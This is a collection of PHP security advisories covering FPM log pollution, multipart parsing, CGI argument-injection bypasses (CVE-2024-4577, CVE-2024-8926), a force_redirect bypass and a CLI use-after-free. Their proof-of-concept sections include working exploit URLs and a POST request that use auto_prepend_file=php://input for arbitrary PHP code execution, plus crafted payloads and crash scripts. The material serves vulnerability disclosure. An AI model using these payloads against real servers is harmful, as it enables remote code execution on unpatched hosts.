Using the following code, it is possible to reproduce the described behavior on log pollution, up to 4 characters.
The function `fpm_stdio_child_said` has been extracted and adapted so it can read data from a buffer instead of a file descriptor: 

``` C
#include "fuzzer.h"

#include "Zend/zend.h"
#include "main/php_config.h"
#include "main/php_main.h"
#include "sapi/fpm/fpm/fpm.h"
#include "sapi/fpm/fpm/fpm_children.h"
#include "sapi/fpm/fpm/fpm_stdio.h"

#include <stdio.h>
#include <stdint.h>
#include <stdlib.h>

#include "fuzzer-sapi.h"


#define FPM_STDIO_CMD_FLUSH "\0fscf"
#define BUFF_SIZE 8192


static void fpm_stdio_child_said_poc(char *Data, size_t Size, uint32_t buffer) /* {{{ */
{

	char *buf = Data;
	int is_stdout;
	int in_buf = 0, cmd_pos = 0, pos, start;
	int read_fail = 0, create_log_stream;
    size_t read_bytes = 0;
	struct zlog_stream *log_stream;


    log_stream = malloc(sizeof(struct zlog_stream));
    zlog_stream_init_ex(log_stream, ZLOG_WARNING, STDERR_FILENO);
    log_stream->use_buffer = buffer;
    log_stream->buf_init_size = 1024; //added
    zlog_stream_set_decorating(log_stream, 1);
    zlog_stream_set_wrapping(log_stream, ZLOG_TRUE);
    zlog_stream_set_msg_prefix(log_stream, STREAM_SET_MSG_PREFIX_FMT,
            "www", (int) 99999, "stdout");
    zlog_stream_set_msg_quoting(log_stream, ZLOG_TRUE);
    zlog_stream_set_is_stdout(log_stream, 1);
    zlog_stream_set_child_pid(log_stream, 99999);

    size_t readTotalBytes = 0;
    int iteration = 0;

	while (1) {
    read_stdio:
        buf += read_bytes;
        readTotalBytes += read_bytes;

        if (readTotalBytes == Size) {
            in_buf = 0;
            break;
        } else if (readTotalBytes + 1023 > Size) {
            in_buf = (int)(Size - readTotalBytes);
            
        } else {
            in_buf = 1023;
        }

        read_bytes = in_buf;
            
		if (in_buf <= 0) { /* no data */
				/* pipe is closed or error */
			read_fail = (in_buf < 0) ? in_buf : 1;
			break;
		}
		start = 0;
		if (cmd_pos > 0) {
			if 	((sizeof(FPM_STDIO_CMD_FLUSH) - cmd_pos) <= in_buf &&
					!memcmp(buf, &FPM_STDIO_CMD_FLUSH[cmd_pos], sizeof(FPM_STDIO_CMD_FLUSH) - cmd_pos)) {
				zlog_stream_finish(log_stream);
				start = cmd_pos;
			} else {
				zlog_stream_str(log_stream, &FPM_STDIO_CMD_FLUSH[0], cmd_pos);
			}
			cmd_pos = 0;
		}
		for (pos = start; pos < in_buf; pos++) {
			switch (buf[pos]) {
				case '\n':
					zlog_stream_str(log_stream, buf + start, pos - start);
					zlog_stream_finish(log_stream);
					start = pos + 1;
					break;
				case '\0':
					if (pos + sizeof(FPM_STDIO_CMD_FLUSH) <= in_buf) {
						if (!memcmp(buf + pos, FPM_STDIO_CMD_FLUSH, sizeof(FPM_STDIO_CMD_FLUSH))) {
							zlog_stream_str(log_stream, buf + start, pos - start);
							zlog_stream_finish(log_stream);
							start = pos + sizeof(FPM_STDIO_CMD_FLUSH);
							pos = start - 1;
                            
						}
					} else if (!memcmp(buf + pos, FPM_STDIO_CMD_FLUSH, in_buf - pos)) {
						cmd_pos = in_buf - pos;
						zlog_stream_str(log_stream, buf + start, pos - start);
						goto read_stdio;
					}
					break;
			}
		}
		if (start < pos) {
			zlog_stream_str(log_stream, buf + start, pos - start);
		}

        in_buf = 0;
	}

	if (read_fail && log_stream) {
        zlog_stream_set_msg_suffix(log_stream, NULL, ", pipe is closed");
        zlog_stream_finish(log_stream);
	}

    zlog_stream_destroy(log_stream);
    if(log_stream)
        free(log_stream);
}


int main(int argc, char **argv) {
	char input[BUFF_SIZE+1];
    memset(input, 0, BUFF_SIZE+1);
    FILE * fptr = NULL;

    if(argc > 1 && argc == 2) {
        fptr = fopen(argv[1], "rb");
        fread(input, BUFF_SIZE, 1, fptr);

    } else {
        fgets(input, BUFF_SIZE, stdin);
    }

    for(int i=0; i<2; i++) {
        fpm_stdio_child_said_poc(input, BUFF_SIZE, i);
    }
    if (fptr)
        fclose(fptr);
	return 0;
}
```

As a first demonstration, we're filling the buffer with data and ends it with the first character of `FPM_STDIO_CMD_FLUSH` so that the end of the buffer will contains `\[...]AAAQuarkslab\0\0`

``` shell
root@r:~/php-src# python3 -c 'print("A" * 1013 + "Quarkslab"+ "\0fscf\0" + "Quarkslab")' | ./sapi/fuzzer/php-fuzz-std-fpm
[24-Jul-2024 15:02:00] WARNING: [pool www] child 99999 said into stdout: "AAA[...]AAA"
[24-Jul-2024 15:02:00] WARNING: [pool www] child 99999 said into stdout: "AAA[...]AAAQuarkslab"
[24-Jul-2024 15:02:00] WARNING: [pool www] child 99999 said into stdout: "scfQuarkslab"
```

The null character isn't showed because the shell ignores it but it is included in the output.

In order to suppress up to 4 characters, one has to write all the characters of  `FPM_STDIO_CMD_FLUSH` except the last one in the end of the buffer :

``` shell
root@r:~/php-src# python3 -c 'print("A" * 1009 + "Quarkslab"+ "\0fscf\0" + "Quarkslab")' | ./sapi/fuzzer/php-fuzz-std-fpm
[24-Jul-2024 16:12:08] WARNING: [pool www] child 99999 said into stdout: "AAA[...]AAA"
[24-Jul-2024 16:12:08] WARNING: [pool www] child 99999 said into stdout: "AAA[...]AAAQuarkslab"
[24-Jul-2024 16:12:08] WARNING: [pool www] child 99999 said into stdout: "kslab"
```

### Impact
The impact is low.
Users of PHP-FPM that redirect `stdout` and `stderr` of the workers towards the master process are be affected. If the length of the messages can be controlled, logs can be polluted by including part of `FPM_STDIO_CMD_FLUSH`, or stripped from up to 4 characters. 
If a SYSLOG is configured and a null character can be injected in the messages sent by the workers, it seems that the rest of the log is not sent.


## GHSA-9pqp-7h25-4f32 — Erroneous parsing of multipart form data
- CVE: CVE-2024-8925 | Severity: low | CVSS: 3.1 `CVSS:3.1/AV:N/AC:H/PR:L/UI:N/S:U/C:N/I:L/A:N` | CWE: CWE-1286
- Published: 2024-09-27T17:50:21Z | URL: https://github.com/php/php-src/security/advisories/GHSA-9pqp-7h25-4f32
- Affected /: vulnerable < 8.1.30 patched 8.1.30
- Affected /: vulnerable < 8.2.24 patched 8.2.24
- Affected /: vulnerable < 8.3.12 patched 8.3.12
- Credits: mihailkirov

### Summary
Erroneous parsing of multipart form data contained in an HTTP POST request could lead to legitimate data not being processed thus, violating data integrity. 

### Details

A bug was discovered in the parsing of multipart form data contents, affecting both file and input form data. If a multipart form data payload contains a valid prefix `X` of the defined boundary `B` such that  `5Kib` < `|X|` < `|B|` < `8Kib`, the logic responsible for parsing and storing the multipart payload fails to correctly extract the contents between two boundaries. This results in a violation of data integrity. The issue lies in the partial match handling in the following function:

```c
// main/rfc1867.c:556
/*
 * Search for a string in a fixed-length byte string.
 * If partial is true, partial matches are allowed at the end of the buffer.
 * Returns NULL if not found, or a pointer to the start of the first match.
 */
static void *php_ap_memstr(char *haystack, int haystacklen, char *needle, int needlen, int partial)
{
	int len = haystacklen;
	char *ptr = haystack; 
	/* iterate through first character matches */
	while( (ptr = memchr(ptr, needle[0], len)) ) {
		/* calculate length after match */
		len = haystacklen - (ptr - (char *)haystack); // 
		if (memcmp(needle, ptr, needlen < len ? needlen : len) == 0 && (partial || len >= needlen)) { // partial match here if partial != 0
			break;
		}
		/* next character */
		ptr++; len--;
	}
	return ptr;
}
```

This is called by the following functions when the contents between two boundaries have to be extracted after parsing the MIME headers:

```c
// main/rfc1867.c:580
static size_t multipart_buffer_read(multipart_buffer *self, char *buf, size_t bytes, int *end)
{
	size_t len, max;
	char *bound;
	
	/* fill buffer if needed */
	if (bytes > (size_t)self->bytes_in_buffer) {
		fill_buffer(self);
	}
	int i=0;
	while (self->buf_begin[i] && self->buf_begin[i] != '\r' ) i++;
	
	/* look for a potential boundary match, only read data up to that point */
	if ((bound = php_ap_memstr(self->buf_begin, self->bytes_in_buffer, self->boundary_next, self->boundary_next_len, 1))) { // partial match on
		max = bound - self->buf_begin;
		if (end && php_ap_memstr(self->buf_begin, self->bytes_in_buffer, self->boundary_next, self->boundary_next_len, 0)) {
			*end = 1;
		}
	} else {
		max = self->bytes_in_buffer;
	}
	/* maximum number of bytes we are reading */
	len = max < bytes-1 ? max : bytes-1;
	
	/* if we read any data... */
	if (len > 0) {
		/* copy the data */
		memcpy(buf, self->buf_begin, len);
		buf[len] = 0;
		if (bound && len > 0 && buf[len-1] == '\r') {
			buf[--len] = 0;
		}
		
		/* update the buffer */
		self->bytes_in_buffer -= (int)len;
		self->buf_begin += len;
	}
	return len;
}
/*
  XXX: this is horrible memory-usage-wise, but we only expect
  to do this on small pieces of form data.
*/
static char *multipart_buffer_read_body(multipart_buffer *self, size_t *len)
{
	char buf[FILLUNIT], *out=NULL; // FILLUNIT = 5*1024
	size_t total_bytes=0, read_bytes=0;
	while((read_bytes = multipart_buffer_read(self, buf, sizeof(buf), NULL))) {
		out = erealloc(out, total_bytes + read_bytes + 1);
		memcpy(out + total_bytes, buf, read_bytes);
		total_bytes += read_bytes;
	}
	if (out) {
		out[total_bytes] = '\0';
	}
	*len = total_bytes;
	return out;
}
```



### PoC
The below `python` payload was used in a PHP-FPM environment coupled with a Nginx server. No particular configuration was used to couple the services. Two payloads triggering the bug are presented below:

```python
# payload 1 - the string "\r\n--e932" is not included in the constructed data structure later 
# on submitted to a PHP script
boundary = "e932eddb2559cca708c5cb806f24abfb
content_type = f"multipart/form-data; boundary={boundary}"
msg2 =  f'--{boundary}\r\nContent-Disposition: form-data; name="koko"\r\n\r\n' \
+ 'A'*(5068+44) + f'\r\n--e932\n--{boundary}--' 
```

```python
# payload 1 - the payload "\r\n--{boundary[:len(boundary)-5]}' + 'C'*100 " is again not included 
# in the constructed data structure later on submitted to a PHP script

boundary = 'A'*(6*1024)
content_type = f"multipart/form-data; boundary={boundary}"
body = f'--{boundary}\r\n' + 'Content-Disposition: form-data; name="koko"\r\n\r\n' \
+ f'BBB\r\n--{boundary[:len(boundary)-5]}' + 'C'*100 + f"\r\n--{boundary}--"

```

The above payloads illustrate that a prefix of the boundary is considered as a valid boundary and the processing of what is after this prefix stops.

The PHP script which can be use to illustrate the bug by writing the contents of the form into a file is the following:

```php
$name = $_POST['koko']; 
$file_path = '/tmp/parsing-bug.txt';
$file = fopen($file_path, 'w');
if ($file) {
        fwrite($file, $name . PHP_EOL);        
        fclose($file);
        echo 'The name has been successfully written to the file.';
  }

```
To confirm that the 100 "C"s from the second payload are not included in the resulting file:

```bash
# tr -cd 'C' < /tmp/parsing-bug.txt | wc -c
0
```

### Impact

The parsing bug violates data integrity. In the context where an attacker is capable of inserting a maliciously crafted payload at a desired location alongside other legitimate user payloads and is under control of other request parts such as the boundary, they can exclude portions of the legitimate data. 




## GHSA-p99j-rfp4-xqvq — PHP CGI Parameter Injection Vulnerability (CVE-2024-4577 bypass)
- CVE: CVE-2024-8926 | Severity: medium | CVSS: None `None` | CWE: 
- Published: 2024-09-27T17:50:38Z | URL: https://github.com/php/php-src/security/advisories/GHSA-p99j-rfp4-xqvq
- Affected /: vulnerable < 8.1.30 patched 8.1.30
- Affected /: vulnerable < 8.2.24 patched 8.2.24
- Affected /: vulnerable < 8.3.12 patched 8.3.12

# PHP CGI Parameter Injection Vulnerability

This vulnerability is a bypass of CVE-2024-4577 when using a non-standard configuration of Windows codepages, only obtainable through the registry by pointing the ACP codepage to an OEM codepage. The required configuration is unlikely to occur in a real environment.

## Reproduction:
The reproduction environment is similar to CVE-2024-4577.

1. Install xampp on Windows and uncomment the following content in httpd-xampp.conf:

```
#
# PHP-CGI setup
#
<FilesMatch "\.php$">
    SetHandler application/x-httpd-php-cgi
</FilesMatch>
<IfModule actions_module>
    Action application/x-httpd-php-cgi "/php-cgi/php-cgi.exe"
</IfModule>
```

2. Download the latest PHP installation package.
https://windows.php.net/downloads/releases/php-8.3.8-nts-Win32-vs16-x64.zip
After decompression, stop xampp first, and then copy all the decompressed files to C:\xampp\php .
This is because xampp has not updated the latest version of PHP, so we need to update it manually.

3. Modify the ACP and OEMCP fields under the registry `\HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\Nls\CodePage` to 437
Restart the system

4. POC
https://xxxxurlxxxx.com/?%a8-s%a8

or 

```
POST /?%a8-d%a8+allow_url_include%3d1+%a8-d%a8+auto_prepend_file%3dphp://input HTTP/1.1
Host: {{host}}
User-Agent: curl/8.3.0
Accept: */*
Content-Length: 24
Content-Type: application/x-www-form-urlencoded
Connection: keep-alive

<?php
phpinfo();
?> 
```

## Vulnerability principle:
In many code pages, Windows converts some wide characters to ", such as 0xa8 in 437 code page.
When querystring is %a8-s%a8, Windows will first convert %a8 to ", and then remove the quotation marks before and after the command line parameters, that is, remove the quotation marks before and after -s.
Finally, php-cgi.exe extracts only -s from argv, successfully bypassing the patch for CVE-2024-4577.

## Affected scope:
Latest version of PHP
**Affected code page:**
"37"="c_037.nls"         ;IBM EBCDIC* U.S./Canada
"1026"="c_1026.nls"      ;IBM EBCDIC* Latin-5 Turkey
C_1047.NLS
C_1140.NLS
C_1142.NLS
C_1143.NLS
C_1144.NLS
C_1145.NLS
C_1146.NLS
C_1147.NLS
C_1148.NLS
C_1149.NLS
"20273"="c_20273.nls"    ;IBM EBCDIC  Germany
"20277"="c_20277.nls"    ;IBM EBCDIC  Denmark/Norway
"20278"="c_20278.nls"    ;IBM EBCDIC  Finland/Sweden
"20280"="c_20280.nls"    ;IBM EBCDIC  Italy
"20284"="c_20284.nls"    ;IBM EBCDIC  Latin America/Spain
"20285"="c_20285.nls"    ;IBM EBCDIC  United Kingdom
"20290"="c_20290.nls"    ;IBM EBCDIC  Japanese Katakana Extended
"20297"="c_20297.nls"    ;IBM EBCDIC  France
"20420"="c_20420.nls"    ;IBM EBCDIC  Arabic
"20423"="c_20423.nls"    ;IBM EBCDIC  Greek
C_20424.NLS
"20833"="c_20833.nls"    ;IBM EBCDIC  Korean Extended
"20838"="c_20838.nls"    ;IBM EBCDIC  Thai
"20871"="c_20871.nls"    ;IBM EBCDIC  Icelandic
"20880"="c_20880.nls"    ;IBM EBCDIC  Cyrillic
"20905"="c_20905.nls"    ;IBM EBCDIC  Turkish
C_20924.NLS
"21025"="c_21025.nls"    ;IBM EBCDIC  Cyrillic
"437"="c_437.nls"        ;OEM*     United States
"500"="c_500.nls"        ;IBM EBCDIC*   International
"860"="c_860.nls"        ;OEM*      Portuguese
"861"="c_861.nls"        ;OEM*      Icelandic
"862"="c_862.nls"        ;OEM       Hebrew
"865"="c_865.nls"        ;OEM*      Nordic
"870"="c_870.nls"        ;IBM EBCDIC     Latin-2 Multilingual/ROECE
"875"="c_875.nls"        ;IBM EBCDIC       Greece

---

I overlooked the difference between ANSI and OEM code pages in my initial analysis.
Windows code pages are divided into ANSI and OEM code pages, where ANSI is used for GUI programs and OEM for console programs.
The previously mentioned affected code pages are all OEM code pages, while the xampp environment uses ANSI code pages for creating subprocesses.

Therefore, changing the ACP field in the registry to 437 in the previous reproduction step is a configuration that is unlikely to occur in a real environment.

But this is still a potential security issue with php-cgi.exe:  If a command line program like xampp uses php-cgi.exe in a similar form, problems may still occur.  
In addition, there are actually some wide characters in the ANSI code page that can be converted to double quotes too, such as 0x2ba in the 1250 ANSI code page, but Apache limits our data range when expanding the input data to UTF-16. We can only look for wide characters that may be exploited in the range of 0x007f - 0x00ff, which makes 0x2ba unusable. Once other web servers break this limitation, php-cgi.exe may still have problems.

From  HuanGMz, s0duku, m4yfly from TianGong Team of Legendsec at Qi'anxin Group

## GHSA-94p6-54jq-9mwp — cgi.force_redirect configuration is bypassable due to the environment variable collision
- CVE: CVE-2024-8927 | Severity: medium | CVSS: 5.3 `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:L/I:N/A:N` | CWE: 
- Published: 2024-09-27T17:51:24Z | URL: https://github.com/php/php-src/security/advisories/GHSA-94p6-54jq-9mwp
- Affected /: vulnerable < 8.1.30 patched 8.1.30
- Affected /: vulnerable < 8.2.24 patched 8.2.24
- Affected /: vulnerable < 8.3.12 patched 8.3.12
- Credits: Ry0taK

### Summary
According to <https://www.php.net/manual/en/security.cgi-bin.force-redirect.php>, the configuration directive [`cgi.force_redirect`](https://www.php.net/manual/en/ini.core.php#ini.cgi.force-redirect) prevents anyone from calling PHP directly with a URL like `http://host.example/cgi-bin/php/secretdir/script.php`.  
The default value of `cgi.force_redirect` is `1`.

But there is a bug that can cause attackers to bypass restrictions and access php-cgi directly.

### Details

Both `REDIRECT_STATUS` or `HTTP_REDIRECT_STATUS` are considered legal environment variable while `cgi.force_redirect` is turned on:

https://github.com/php/php-src/blob/master/sapi/cgi/cgi_main.c#L1905

```c
	/* check force_cgi after startup, so we have proper output */
	if (cgi && CGIG(force_redirect)) {
		/* Apache will generate REDIRECT_STATUS,
		 * Netscape and redirect.so will generate HTTP_REDIRECT_STATUS.
		 * redirect.so and installation instructions available from
		 * http://www.koehntopp.de/php.
		 *   -- kk@netuse.de
		 */
		if (!getenv("REDIRECT_STATUS") &&
			!getenv ("HTTP_REDIRECT_STATUS") &&
			/* this is to allow a different env var to be configured
			 * in case some server does something different than above */
			(!CGIG(redirect_status_env) || !getenv(CGIG(redirect_status_env)))
		) {
			zend_try {
				SG(sapi_headers).http_response_code = 400;
				PUTS("<b>Security Alert!</b> The PHP CGI cannot be accessed directly.\n\n\
<p>This PHP CGI binary was compiled with force-cgi-redirect enabled.  This\n\
means that a page will only be served up if the REDIRECT_STATUS CGI variable is\n\
set, e.g. via an Apache Action directive.</p>\n\
<p>For more information as to <i>why</i> this behaviour exists, see the <a href=\"http://php.net/security.cgi-bin\">\
manual page for CGI security</a>.</p>\n\
<p>For more information about changing this behaviour or re-enabling this webserver,\n\
consult the installation file that came with this distribution, or visit \n\
<a href=\"http://php.net/install.windows\">the manual page</a>.</p>\n");
			} zend_catch {
			} zend_end_try();
#if defined(ZTS) && !defined(PHP_DEBUG)
			/* XXX we're crashing here in msvc6 debug builds at
			 * php_message_handler_for_zend:839 because
			 * SG(request_info).path_translated is an invalid pointer.
			 * It still happens even though I set it to null, so something
			 * weird is going on.
			 */
			tsrm_shutdown();
#endif
			free(bindpath);
			return FAILURE;
		}
	}
```

Unexpectedly, `Redirect-Status` header is converted to the `HTTP_REDIRECT_STATUS` environment variable, allowing the attacker to bypass the `cgi.force_redirect` variable through HTTP headers.

### Impact
The `cgi.force_redirect` configuration can be bypassed.

While this does not pose significant security risks in most common configurations, certain configurations that modifies the `SCRIPT_FILENAME` environment variable may allow the arbitrary file inclusion.

## GHSA-3qgc-jrrr-25jv — PHP RCE: A Bypass of CVE-2012-1823, Argument Injection in PHP-CGI
- CVE: CVE-2024-4577 | Severity: high | CVSS: None `None` | CWE: CWE-20
- Published: 2024-09-28T17:37:20Z | URL: https://github.com/php/php-src/security/advisories/GHSA-3qgc-jrrr-25jv
- Affected /: vulnerable < 8.3.8 patched 8.3.8
- Affected /: vulnerable < 8.2.20 patched 8.2.20
- Affected /: vulnerable < 8.1.29 patched 8.1.29
- Credits: orangetw

Hi, 

I am Orange Tsai from DEVCORE Research Team. We recently found a vulnerability on PHP. We have reproduced the issues in the latest version of PHP 8.3.6 and would like to report it to you. Please check the attached document for details.

This advisory is in accordance with our vulnerability disclosure policy, which will be publicly disclosed after 90 days. Our aim is to ensure that vulnerabilities can be patched in a timely manner. Although it’s not a hard deadline, we still hope you can fix this vulnerability before August 04, 2024.

Please let me know if you have any questions, thanks!


# Impact

An attacker can execute arbitrary PHP code on the remote server. This vulnerability affects the PHP built with Windows.




# Details

The PHP-CGI which configured under Apache HTTP Server accepts the command-line arguments by default. This behavior was prove to vulnerable, and tracked as [CVE-2012-1823](https://bugs.php.net/bug.php?id=61910) before. The PHP published the following code to patch the vulnerability:

***# Path: sapi/cgi/cgi_main.c:1801** https://github.com/php/php-src/blob/php-8.0.30/sapi/cgi/cgi_main.c#L1801*

```c
/* {{{ main */
int main(int argc, char *argv[])
{
	int free_query_string = 0;
	int exit_status = SUCCESS;
	int cgi = 0, c, i;
	size_t len;
	zend_file_handle file_handle;
	char *s;
    
	// ...
    
	// [1] this is the patch of CVE-2012-1823
	if((query_string = getenv("QUERY_STRING")) != NULL && strchr(query_string, '=') == NULL) {
		/* we've got query string that has no = - apache CGI will pass it to command line */
		unsigned char *p;
		decoded_query_string = strdup(query_string);
		php_url_decode(decoded_query_string, strlen(decoded_query_string));
		for (p = (unsigned char *)decoded_query_string; *p &&  *p <= ' '; p++) {
			/* skip all leading spaces */
		}
		if(*p == '-') {
			skip_getopt = 1;
		}
		free(decoded_query_string);
	}
    
	while (!skip_getopt && (c = php_getopt(argc, argv, OPTIONS, &php_optarg, &php_optind, 0, 2)) != -1) {
		switch (c) {
			// process the arguments
        }
        
    }
```

This argument `argv` is based on the `QUERY_STRING`, and the patch checks for no leading hyphen on the `QUERY_STRING` to ensure there are no dangerous arguments. However, if the binding between `argv` and `QUERY_STRING` is broken, the vulnerability of PHP-CGI Argument Injection would reappear!

This patch will fail under the Windows system. Internally, Windows uses UCS-2 as its character set. Any characters passed to the ANSI Win32 API (such as `GetCommandLineA`), especially those with code point greater than 0x80, will be mapped to the corresponding UCS-2 code points by the current code page.

The Windows internal also introduces a "Best-Fit" feature that replace the character if there is a more suitable character to display in the destination code page. 

The description and specification can be found here:
* [WindowsBestFit/readme.txt](https://www.unicode.org/Public/MAPPINGS/VENDORS/MICSFT/WindowsBestFit/readme.txt)
* [2.2.2.1.1 WCTABLE](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-ucoderef/d1980631-6401-428e-a49d-d71394be7da8)

This "Best-Fit" behavior also introduces some quirks to bypass the original fix. For example: the best-fit replacement of the code point 0xAD (soft-hyphen) is the normal hyphen 0x2D under the code page 932, 936 and 950. That leads to the bypass. 

For a default PHP-CGI configuration under Apache HTTP Server + Windows, the original PoC would no longer work because of the patch of CVE-2012-1823.
> http://server/index.php?-s

However, if the attacker change the `-` to `%ad`, it bypasses the patch and inject `-s` to show the PHP source code...
> `http://server/index.php?%ads`

Here is a small PoC to demonstrate the quirk:

```bash
#include <stdio.h>

int main(int argc, char *argv[], char *env[]) {
    if (argc == 2) printf("[1] = %s\n", argv[1]);
    return 0;
}
```

You can build it under the Visual Studio, and check the above quirk:

```
C:\Users\orange\source\repos\test-cli\x64\Debug> dir 
test-cli.exe    test.py

C:\Users\orange\source\repos\test-cli\x64\Debug> type test.py
from subprocess import check_output
print(check_output(['./test-cli.exe', '\xads']))

C:\Users\orange\source\repos\test-cli\x64\Debug> python3 test.py
b'./test-cli.exe -s\r\n
```


# PoC

In theory, this vulnerability affects all PHP-CGI installations that are running under Apache HTTP Server on Windows. However, the Apache HTTP Server did not accept the UTF-8 during the request processing. To meet the vulnerable scenario, the condition must meets **(1) The code page has the "Best-Fit" behavior** and (2) **A code point smaller than 0xFF that maps to 0x2D**. 

Only the PHP-CGI under the Windows whose region are from Japan, China, Hong Kong, Macao, Singapore and Taiwan are affected.

To reproduce the vulnerability, we have set up a demo on a system running Windows 11 and the latest version of [XAMPP](https://www.apachefriends.org/download.html). Although the PHP version included with the latest XAMPP release is not up-to-date, it is sufficient for this demonstration. We have verified that the bug can be reproduced on the latest PHP version, 8.3.6. This setup is solely for demonstration purposes.


## 1. Check the Windows 11 is the latest version

![image](https://github.com/php/php-src/assets/3805558/e5eb2bfb-6628-427c-aabc-ca8f6763f350)


## 2. Ensure the locale is in one of the vulnerable region from `Windows` -> `Settings` -> `Time & language` -> `Language & region` -> `Administrative language settings` -> `Change system locale...`. Here we use Japan as an example. 

![image](https://github.com/php/php-src/assets/3805558/080bf2ee-ca78-4122-ac8f-f84b99559192)

## 3. Exploit scenarios:

### 3-1. If the target server is running under the PHP-CGI mode, you can just verify the vulnerability by appending the `-s` option:

> `http://server/index.php?%ads`

![image](https://github.com/php/php-src/assets/3805558/ec6513fe-8620-4a25-bd2a-f35a788d1303)

### 3-2. If the `php-cgi.exe` is exposed externally, it can also be exploited without any additional change. XAMPP is exactly in this situation. The default XAMPP installation is VULNERABLE BY DEFAULT. You can just install the latest version of XAMPP [here](https://www.apachefriends.org/download.html), and get arbitrary PHP code execution by `auto_prepend_file`:

> `http://server/php-cgi/php-cgi.exe?%add+allow_url_include%3don+-d+auto_prepend_file%3dphp%3a//input`

*PS: Please note the `Redirect-Status` header matters.*

![image](https://github.com/php/php-src/assets/3805558/c320768a-a9aa-4d8c-b60b-6c25db8fae4e)


# Credit Discovery To
Orange Tsai ([@orange_8361](https://twitter.com/orange_8361)) from DEVCORE Research Team


## GHSA-4w77-75f9-2c8w — Heap-Use-After-Free in sapi_read_post_data Processing in CLI SAPI Interface
- CVE: None | Severity: low | CVSS: None `None` | CWE: 
- Published: 2024-11-21T18:15:01Z | URL: https://github.com/php/php-src/security/advisories/GHSA-4w77-75f9-2c8w
- Affected /: vulnerable < 8.1.31 patched 8.1.31
- Affected /: vulnerable < 8.2.26 patched 8.2.26
- Affected /: vulnerable < 8.3.14 patched 8.3.14
- Credits: frostb1ten

### Summary
A heap-use-after-free vulnerability in the sapi_read_post_data function within PHP’s CLI server allows an attacker to potentially exploit memory safety issues during POST request processing.


### Details
The vulnerability resides in the `php_cli_server_client_populate_request_info` function in PHP's CLI SAPI. This results in the handling of a dangling `content_type` pointer at line 175 of SAPI.c. The CLI improperly manages memory during the processing of content_type, leading to a use-after-free condition that could result in memory corruption. The issue is triggered by specific crafted POST data, as shown by the following AddressSanitizer output:
```
==82343==ERROR: AddressSanitizer: heap-use-after-free on address 0x50600001ecf8 at pc 0x55555581b44f bp 0x7fffffffdcf0 sp 0x7fffffffd4b8
READ of size 34 at 0x50600001ecf8 thread T0
    #1 0x5555563bfadb in sapi_read_post_data /php-8.3.13/main/SAPI.c:175:43
    #2 0x5555563bfadb in sapi_activate /php-8.3.13/main/SAPI.c:469:4
```


### PoC
1. `exploit.py`
```py
import requests

url = 'http://localhost:8080/exploit.php'

php_crash_data = "AAAAAAA"

print("Sending payload 1...")
hex_response = requests.post(url, data={'input': php_crash_data})

print("\nSending payload 2...")
raw_response = requests.post(url, data=php_crash_data)

```

2. `exploit.php`
```php
<?php
$binary_data = file_get_contents('php://input');
echo $binary_data ? "Received Data:\n$binary_data" : "No input provided or data was empty.";
?>
```

3. Start the PHP server compiled with ASAN: In the directory containing exploit.php, run: `./sapi/cli/php -S localhost:8080 &`
2. Run the exploit: Execute the PoC script by running: `python3 exploit.py`

Resulted in this output:
```c
root@32fbd16f3ed1:/php-8.3.13# ./sapi/cli/php -S localhost:8080 &
[1] 82343
root@32fbd16f3ed1:/php-8.3.13# [Sat Nov  9 07:08:06 2024] PHP 8.3.13 Development Server (http://localhost:8080) started

root@32fbd16f3ed1:/php-8.3.13# python3 exploit.py
Sending payload 1...
[Sat Nov  9 07:08:14 2024] [::1]:54356 Accepted
[Sat Nov  9 07:08:14 2024] [::1]:54356 [200]: POST /exploit.php
[Sat Nov  9 07:08:14 2024] [::1]:54356 Closing

Sending payload 2...
[Sat Nov  9 07:08:14 2024] [::1]:54360 Accepted
=================================================================
==82343==ERROR: AddressSanitizer: heap-use-after-free on address 0x50600001ecf8 at pc 0x55555581b44f bp 0x7fffffffdcf0 sp 0x7fffffffd4b8
READ of size 34 at 0x50600001ecf8 thread T0
    #0 0x55555581b44e in strlen (/php-8.3.13/sapi/cli/php+0x41b44e) (BuildId: 712b3d4fbdcb978a011679cd1c90ada321af14cf)
    #1 0x5555563bfadb in sapi_read_post_data /php-8.3.13/main/SAPI.c:175:43
    #2 0x5555563bfadb in sapi_activate /php-8.3.13/main/SAPI.c:469:4
    #3 0x555556394fce in php_request_startup /php-8.3.13/main/main.c:1795:3
    #4 0x555556c42e7b in php_cli_server_request_startup /php-8.3.13/sapi/cli/php_cli_server.c:2236:17
    #5 0x555556c42e7b in php_cli_server_dispatch /php-8.3.13/sapi/cli/php_cli_server.c:2316:18
    #6 0x555556c42e7b in php_cli_server_recv_event_read_request /php-8.3.13/sapi/cli/php_cli_server.c:2660:11
    #7 0x555556c46447 in php_cli_server_do_event_for_each_fd_callback /php-8.3.13/sapi/cli/php_cli_server.c:2745:5
    #8 0x555556c3c8e7 in php_cli_server_poller_iter_on_active /php-8.3.13/sapi/cli/php_cli_server.c:932:20
    #9 0x555556c3c8e7 in php_cli_server_do_event_for_each_fd /php-8.3.13/sapi/cli/php_cli_server.c:2765:17
    #10 0x555556c3c8e7 in php_cli_server_do_event_loop /php-8.3.13/sapi/cli/php_cli_server.c:2777:4
    #11 0x555556c3c8e7 in do_cli_server /php-8.3.13/sapi/cli/php_cli_server.c:2909:17
    #12 0x555556c272bd in main /php-8.3.13/sapi/cli/php_cli.c:1344:18
    #13 0x7ffff75301c9 in __libc_start_call_main csu/../sysdeps/nptl/libc_start_call_main.h:58:16
    #14 0x7ffff753028a in __libc_start_main csu/../csu/libc-start.c:360:3
    #15 0x555555803bc4 in _start (/php-8.3.13/sapi/cli/php+0x403bc4) (BuildId: 712b3d4fbdcb978a011679cd1c90ada321af14cf)

0x50600001ecf8 is located 24 bytes inside of 64-byte region [0x50600001ece0,0x50600001ed20)
freed by thread T0 here:
    #0 0x55555589e77a in free (/php-8.3.13/sapi/cli/php+0x49e77a) (BuildId: 712b3d4fbdcb978a011679cd1c90ada321af14cf)
    #1 0x55555667fff8 in zend_hash_destroy /php-8.3.13/Zend/zend_hash.c:1775:7

previously allocated by thread T0 here:
    #0 0x55555589ea13 in malloc (/php-8.3.13/sapi/cli/php+0x49ea13) (BuildId: 712b3d4fbdcb978a011679cd1c90ada321af14cf)
    #1 0x5555564deb49 in __zend_malloc /php-8.3.13/Zend/zend_alloc.c:3128:14

SUMMARY: AddressSanitizer: heap-use-after-free (/php-8.3.13/sapi/cli/php+0x41b44e) (BuildId: 712b3d4fbdcb978a011679cd1c90ada321af14cf) in strlen
